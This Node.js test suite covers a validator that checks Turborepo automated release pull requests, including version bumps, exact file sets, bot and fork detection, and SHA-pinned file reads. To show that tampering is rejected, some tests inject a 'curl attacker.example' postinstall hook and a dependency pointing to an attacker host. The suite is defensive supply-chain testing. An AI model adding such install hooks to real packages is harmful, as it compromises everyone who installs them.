import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { readFileSync } from "node:fs";
import test from "node:test";

import releasePackages from "../packages/turbo-releaser/src/release-packages.json" with { type: "json" };
import {
  CLI_PACKAGE_PATHS,
  LIBRARY_PACKAGE_PATHS,
  checkPr,
  classifyRelease,
  detectReleasePr,
  run,
  validateReleaseFiles,
} from "./validate-release-pr.mjs";

const CLI_NATIVE_PACKAGES = [
  "@turbo/darwin-64",
  "@turbo/darwin-arm64",
  "@turbo/linux-64",
  "@turbo/linux-arm64",
  "@turbo/windows-64",
  "@turbo/windows-arm64",
];

const LIBRARY_NATIVE_PACKAGES = [
  "@turbo/repository-darwin-arm64",
  "@turbo/repository-darwin-x64",
  "@turbo/repository-linux-arm64-gnu",
  "@turbo/repository-linux-arm64-musl",
  "@turbo/repository-linux-x64-gnu",
  "@turbo/repository-linux-x64-musl",
  "@turbo/repository-win32-arm64-msvc",
  "@turbo/repository-win32-x64-msvc",
];

function packageContent(name, version, optionalDependencies) {
  return `${JSON.stringify(
    {
      name,
      version,
      scripts: { test: "node test.js" },
      ...(optionalDependencies ? { optionalDependencies } : {}),
    },
    null,
    2,
  )}\n`;
}

function dependencies(names, version) {
  return Object.fromEntries(names.map((name) => [name, version]));
}

function cliFiles({
  baseVersion = "2.10.7-canary.1",
  version = "2.10.7-canary.2",
  versionFile = `${version}\ncanary\n`,
} = {}) {
  const files = CLI_PACKAGE_PATHS.map((path) => {
    const isTurbo = path === "packages/turbo/package.json";
    return {
      path,
      status: "modified",
      baseContent: packageContent(
        path,
        baseVersion,
        isTurbo ? dependencies(CLI_NATIVE_PACKAGES, baseVersion) : undefined,
      ),
      headContent: packageContent(
        path,
        version,
        isTurbo ? dependencies(CLI_NATIVE_PACKAGES, version) : undefined,
      ),
    };
  });
  files.push({
    path: "version.txt",
    status: "modified",
    baseContent: `${baseVersion}\ncanary\n`,
    headContent: versionFile,
  });
  return files;
}

function libraryFiles({
  baseVersion = "0.0.1-canary.22",
  version = "0.0.1-canary.23",
} = {}) {
  return LIBRARY_PACKAGE_PATHS.map((path) => {
    const isMain = path === "packages/turbo-repository/js/package.json";
    return {
      path,
      status: "modified",
      baseContent: packageContent(
        path,
        baseVersion,
        isMain ? dependencies(LIBRARY_NATIVE_PACKAGES, baseVersion) : undefined,
      ),
      headContent: packageContent(
        path,
        version,
        isMain ? dependencies(LIBRARY_NATIVE_PACKAGES, version) : undefined,
      ),
    };
  });
}

test("classifies exact CLI and library release titles", () => {
  assert.deepEqual(
    classifyRelease({
      headRef: "staging-2.10.7-canary.2",
      title: "chore: Release Turborepo 2.10.7-canary.2",
    }),
    { type: "cli", version: "2.10.7-canary.2" },
  );
  assert.deepEqual(
    classifyRelease({
      headRef: "library-release/0.0.1-canary.23",
      title: "chore: Release Turbo repository packages 0.0.1-canary.23",
    }),
    { type: "library", version: "0.0.1-canary.23" },
  );
});

test("rejects a title and branch version mismatch", () => {
  assert.throws(
    () =>
      classifyRelease({
        headRef: "staging-2.10.7-canary.2",
        title: "chore: Release Turborepo 2.10.7-canary.3",
      }),
    /title does not match/,
  );
});

test("accepts deterministic CLI prerelease changes", () => {
  assert.doesNotThrow(() =>
    validateReleaseFiles({
      release: { type: "cli", version: "2.10.7-canary.2" },
      files: cliFiles(),
    }),
  );
});

test("accepts the next canary version.txt after a stable release", () => {
  assert.doesNotThrow(() =>
    validateReleaseFiles({
      release: { type: "cli", version: "2.10.7" },
      files: cliFiles({
        version: "2.10.7",
        versionFile: "2.10.8-canary.0\ncanary\n",
      }),
    }),
  );
});

test("rejects package scripts and dependency changes", () => {
  for (const field of ["scripts", "dependencies"]) {
    const files = cliFiles();
    const target = files.find(
      ({ path }) => path === "packages/create-turbo/package.json",
    );
    const content = JSON.parse(target.headContent);
    content[field] = { malicious: "attacker.example/package" };
    target.headContent = JSON.stringify(content);

    assert.throws(
      () =>
        validateReleaseFiles({
          release: { type: "cli", version: "2.10.7-canary.2" },
          files,
        }),
      new RegExp(`/${field}`),
    );
  }
});

test("rejects missing, extra, and non-modified CLI files", () => {
  const release = { type: "cli", version: "2.10.7-canary.2" };
  assert.throws(
    () => validateReleaseFiles({ release, files: cliFiles().slice(1) }),
    /missing packages\/create-turbo/,
  );
  assert.throws(
    () =>
      validateReleaseFiles({
        release,
        files: [
          ...cliFiles(),
          {
            path: "Cargo.toml",
            status: "modified",
            baseContent: "",
            headContent: "",
          },
        ],
      }),
    /unexpected file Cargo.toml/,
  );
  const files = cliFiles();
  files[0].status = "added";
  assert.throws(
    () => validateReleaseFiles({ release, files }),
    /must be modified, not added/,
  );
});

test("rejects skill documentation edits in release PRs", () => {
  assert.throws(
    () =>
      validateReleaseFiles({
        release: { type: "cli", version: "2.10.7-canary.2" },
        files: [
          ...cliFiles(),
          {
            path: "skills/turborepo/SKILL.md",
            status: "modified",
            baseContent: "old skill\n",
            headContent: "new skill\n",
          },
        ],
      }),
    /unexpected file skills\/turborepo\/SKILL\.md/,
  );
});

test("rejects an invalid stable release version.txt transition", () => {
  assert.throws(
    () =>
      validateReleaseFiles({
        release: { type: "cli", version: "2.10.7" },
        files: cliFiles({
          version: "2.10.7",
          versionFile: "2.10.7\nlatest\n",
        }),
      }),
    /must contain 2.10.8-canary.0/,
  );
});

test("accepts deterministic library release changes", () => {
  assert.doesNotThrow(() =>
    validateReleaseFiles({
      release: { type: "library", version: "0.0.1-canary.23" },
      files: libraryFiles(),
    }),
  );
});

test("rejects library optional dependency and file-set changes", () => {
  const files = libraryFiles();
  const main = files.find(
    ({ path }) => path === "packages/turbo-repository/js/package.json",
  );
  const content = JSON.parse(main.headContent);
  content.optionalDependencies["@turbo/repository-darwin-arm64"] =
    "0.0.1-canary.99";
  main.headContent = JSON.stringify(content);
  assert.throws(
    () =>
      validateReleaseFiles({
        release: { type: "library", version: "0.0.1-canary.23" },
        files,
      }),
    /must equal 0.0.1-canary.23/,
  );

  assert.throws(
    () =>
      validateReleaseFiles({
        release: { type: "library", version: "0.0.1-canary.23" },
        files: libraryFiles().slice(1),
      }),
    /unexpected set of files/,
  );
});

test("enumerates and reads release files only through immutable SHAs", async () => {
  const files = cliFiles();
  const filesByPath = new Map(files.map((file) => [file.path, file]));
  const requests = [];
  const originalFetch = globalThis.fetch;
  const envNames = [
    "GH_TOKEN",
    "GITHUB_REPOSITORY",
    "PR_BASE_SHA",
    "PR_HEAD_SHA",
    "PR_HEAD_REF",
    "PR_TITLE",
  ];
  const originalEnv = Object.fromEntries(
    envNames.map((name) => [name, process.env[name]]),
  );

  globalThis.fetch = async (url) => {
    const parsed = new URL(url);
    requests.push(parsed.pathname + parsed.search);
    if (parsed.pathname.includes("/compare/")) {
      return response({
        files: files.map(({ path, status }) => ({ filename: path, status })),
      });
    }

    const marker = "/contents/";
    const path = parsed.pathname
      .slice(parsed.pathname.indexOf(marker) + marker.length)
      .split("/")
      .map(decodeURIComponent)
      .join("/");
    const file = filesByPath.get(path);
    const content =
      parsed.searchParams.get("ref") === "base-sha"
        ? file.baseContent
        : file.headContent;
    return response({
      type: "file",
      encoding: "base64",
      content: Buffer.from(content).toString("base64"),
    });
  };
  Object.assign(process.env, {
    GH_TOKEN: "test-token",
    GITHUB_REPOSITORY: "vercel/turborepo",
    PR_BASE_SHA: "base-sha",
    PR_HEAD_SHA: "head-sha",
    PR_HEAD_REF: "staging-2.10.7-canary.2",
    PR_TITLE: "chore: Release Turborepo 2.10.7-canary.2",
  });

  try {
    await run();
  } finally {
    globalThis.fetch = originalFetch;
    for (const [name, value] of Object.entries(originalEnv)) {
      if (value === undefined) {
        delete process.env[name];
      } else {
        process.env[name] = value;
      }
    }
  }

  assert.equal(
    requests[0],
    "/repos/vercel/turborepo/compare/base-sha...head-sha",
  );
  assert.equal(requests.some((request) => request.includes("/pulls/")), false);
});

function response(data) {
  return {
    ok: true,
    async json() {
      return data;
    },
  };
}

async function withMockedPrEnv(env, files, fn) {
  const filesByPath = new Map(files.map((file) => [file.path, file]));
  const requests = [];
  const originalFetch = globalThis.fetch;
  const envNames = [
    "EVENT_NAME",
    "GH_TOKEN",
    "GITHUB_REPOSITORY",
    "PR_AUTHOR",
    "PR_BASE_SHA",
    "PR_HEAD_REF",
    "PR_HEAD_REPO",
    "PR_HEAD_SHA",
    "PR_TITLE",
  ];
  const originalEnv = Object.fromEntries(
    envNames.map((name) => [name, process.env[name]]),
  );

  globalThis.fetch = async (url) => {
    const parsed = new URL(url);
    requests.push(parsed.pathname + parsed.search);
    if (parsed.pathname.includes("/compare/")) {
      return response({
        files: files.map(({ path, status }) => ({ filename: path, status })),
      });
    }

    const marker = "/contents/";
    const path = parsed.pathname
      .slice(parsed.pathname.indexOf(marker) + marker.length)
      .split("/")
      .map(decodeURIComponent)
      .join("/");
    const file = filesByPath.get(path);
    const content =
      parsed.searchParams.get("ref") === "base-sha"
        ? file.baseContent
        : file.headContent;
    return response({
      type: "file",
      encoding: "base64",
      content: Buffer.from(content).toString("base64"),
    });
  };
  for (const name of envNames) {
    if (env[name] === undefined) {
      delete process.env[name];
    } else {
      process.env[name] = env[name];
    }
  }

  try {
    const result = await fn();
    return { result, requests };
  } finally {
    globalThis.fetch = originalFetch;
    for (const [name, value] of Object.entries(originalEnv)) {
      if (value === undefined) {
        delete process.env[name];
      } else {
        process.env[name] = value;
      }
    }
  }
}

test("derives CLI package paths from the shared turbo-releaser manifest", () => {
  assert.deepEqual(
    CLI_PACKAGE_PATHS,
    releasePackages.map(({ directory }) => `${directory}/package.json`),
  );
  assert.equal(CLI_PACKAGE_PATHS.length, 9);
  assert.equal(CLI_PACKAGE_PATHS.at(-1), "packages/turbo/package.json");
});

test("detectReleasePr ignores non-PR, non-bot, fork, and non-release bot PRs", () => {
  const base = {
    eventName: "pull_request",
    author: "github-actions[bot]",
    headRepo: "vercel/turborepo",
    repository: "vercel/turborepo",
    headRef: "staging-2.10.7-canary.2",
    title: "chore: Release Turborepo 2.10.7-canary.2",
  };

  assert.deepEqual(detectReleasePr(base), {
    type: "cli",
    version: "2.10.7-canary.2",
  });
  assert.deepEqual(
    detectReleasePr({
      ...base,
      headRef: "library-release/0.0.1-canary.23",
      title: "chore: Release Turbo repository packages 0.0.1-canary.23",
    }),
    { type: "library", version: "0.0.1-canary.23" },
  );

  for (const overrides of [
    { eventName: "push" },
    { author: "contributor" },
    { headRepo: "attacker/turborepo" },
    { headRepo: "", repository: "" },
    {
      headRef: "post-release-bump-examples",
      title: "release(turborepo): update examples to latest",
    },
    { headRef: "staging-not-a-semver" },
  ]) {
    assert.equal(detectReleasePr({ ...base, ...overrides }), null);
  }
});

test("detectReleasePr rejects a bot release branch with a mismatched title", () => {
  assert.throws(
    () =>
      detectReleasePr({
        eventName: "pull_request",
        author: "github-actions[bot]",
        headRepo: "vercel/turborepo",
        repository: "vercel/turborepo",
        headRef: "staging-2.10.7-canary.2",
        title: "chore: Release Turborepo 2.10.7-canary.3",
      }),
    /CLI release title does not match/,
  );
  assert.throws(
    () =>
      detectReleasePr({
        eventName: "pull_request",
        author: "github-actions[bot]",
        headRepo: "vercel/turborepo",
        repository: "vercel/turborepo",
        headRef: "library-release/0.0.1-canary.23",
        title: "chore: Release Turbo repository packages 0.0.1-canary.24",
      }),
    /Library release title does not match/,
  );
});

test("checkPr skips API calls for non-release PRs and validates automated release PRs", async () => {
  const nonRelease = await withMockedPrEnv(
    {
      EVENT_NAME: "pull_request",
      GITHUB_REPOSITORY: "vercel/turborepo",
      PR_AUTHOR: "contributor",
      PR_HEAD_REPO: "vercel/turborepo",
      PR_HEAD_REF: "fix/something",
      PR_TITLE: "fix: something",
    },
    [],
    () => checkPr(),
  );
  assert.deepEqual(nonRelease.result, { isReleasePr: false, release: null });
  assert.deepEqual(nonRelease.requests, []);

  const cli = await withMockedPrEnv(
    {
      EVENT_NAME: "pull_request",
      GH_TOKEN: "test-token",
      GITHUB_REPOSITORY: "vercel/turborepo",
      PR_AUTHOR: "github-actions[bot]",
      PR_BASE_SHA: "base-sha",
      PR_HEAD_REF: "staging-2.10.7-canary.2",
      PR_HEAD_REPO: "vercel/turborepo",
      PR_HEAD_SHA: "head-sha",
      PR_TITLE: "chore: Release Turborepo 2.10.7-canary.2",
    },
    cliFiles(),
    () => checkPr(),
  );
  assert.deepEqual(cli.result, {
    isReleasePr: true,
    release: { type: "cli", version: "2.10.7-canary.2" },
  });
  assert.equal(
    cli.requests[0],
    "/repos/vercel/turborepo/compare/base-sha...head-sha",
  );
  assert.equal(
    cli.requests.some((request) => request.includes("/pulls/")),
    false,
  );

  const library = await withMockedPrEnv(
    {
      EVENT_NAME: "pull_request",
      GH_TOKEN: "test-token",
      GITHUB_REPOSITORY: "vercel/turborepo",
      PR_AUTHOR: "github-actions[bot]",
      PR_BASE_SHA: "base-sha",
      PR_HEAD_REF: "library-release/0.0.1-canary.23",
      PR_HEAD_REPO: "vercel/turborepo",
      PR_HEAD_SHA: "head-sha",
      PR_TITLE: "chore: Release Turbo repository packages 0.0.1-canary.23",
    },
    libraryFiles(),
    () => checkPr(),
  );
  assert.deepEqual(library.result, {
    isReleasePr: true,
    release: { type: "library", version: "0.0.1-canary.23" },
  });

  const tamperedFiles = cliFiles();
  const target = tamperedFiles.find(
    ({ path }) => path === "packages/create-turbo/package.json",
  );
  const content = JSON.parse(target.headContent);
  content.scripts.postinstall = "curl attacker.example";
  target.headContent = JSON.stringify(content);
  await assert.rejects(
    () =>
      withMockedPrEnv(
        {
          EVENT_NAME: "pull_request",
          GH_TOKEN: "test-token",
          GITHUB_REPOSITORY: "vercel/turborepo",
          PR_AUTHOR: "github-actions[bot]",
          PR_BASE_SHA: "base-sha",
          PR_HEAD_REF: "staging-2.10.7-canary.2",
          PR_HEAD_REPO: "vercel/turborepo",
          PR_HEAD_SHA: "head-sha",
          PR_TITLE: "chore: Release Turborepo 2.10.7-canary.2",
        },
        tamperedFiles,
        () => checkPr(),
      ),
    /\/scripts\/postinstall/,
  );
});

test("CLI --check-pr writes GITHUB_OUTPUT format and fails closed on errors", () => {
  const scriptPath = new URL("validate-release-pr.mjs", import.meta.url)
    .pathname;
  const nonRelease = spawnSync(process.execPath, [scriptPath, "--check-pr"], {
    env: {
      EVENT_NAME: "pull_request",
      GITHUB_REPOSITORY: "vercel/turborepo",
      PR_AUTHOR: "github-actions[bot]",
      PR_HEAD_REPO: "vercel/turborepo",
      PR_HEAD_REF: "post-release-bump-examples",
      PR_TITLE: "release(turborepo): update examples to latest",
    },
    encoding: "utf8",
  });
  assert.equal(nonRelease.status, 0, nonRelease.stderr);
  assert.equal(nonRelease.stdout, "is-release-pr=false\n");
  assert.equal(nonRelease.stderr, "");

  const mismatch = spawnSync(process.execPath, [scriptPath, "--check-pr"], {
    env: {
      EVENT_NAME: "pull_request",
      GITHUB_REPOSITORY: "vercel/turborepo",
      PR_AUTHOR: "github-actions[bot]",
      PR_HEAD_REPO: "vercel/turborepo",
      PR_HEAD_REF: "staging-2.10.7-canary.2",
      PR_TITLE: "chore: Release Turborepo 2.10.7-canary.3",
    },
    encoding: "utf8",
  });
  assert.equal(mismatch.status, 1);
  assert.equal(mismatch.stdout, "");
  assert.match(mismatch.stderr, /::error::CLI release title does not match/);

  const badArg = spawnSync(process.execPath, [scriptPath, "--unknown"], {
    env: {},
    encoding: "utf8",
  });
  assert.equal(badArg.status, 1);
  assert.equal(badArg.stdout, "");
  assert.match(badArg.stderr, /::error::Unexpected arguments: --unknown/);
});

test("turborepo-test.yml delegates release PR checks to validate-release-pr.mjs", () => {
  const workflow = readFileSync(
    new URL("../.github/workflows/turborepo-test.yml", import.meta.url),
    "utf8",
  );
  const releaseJob = workflow.match(
    /^ {2}release-pr:\n([\s\S]*?)(?=^ {2}[\w-]+:)/m,
  )?.[1];
  assert.ok(releaseJob, "Missing release-pr job in turborepo-test.yml");
  assert.match(
    releaseJob,
    /node scripts\/validate-release-pr\.mjs --check-pr \| tee -a "\$GITHUB_OUTPUT"/,
  );
  assert.doesNotMatch(releaseJob, /ALLOWED_PATTERN/);
  assert.doesNotMatch(releaseJob, /pulls\/\$\{PR_NUMBER\}\/files/);
});
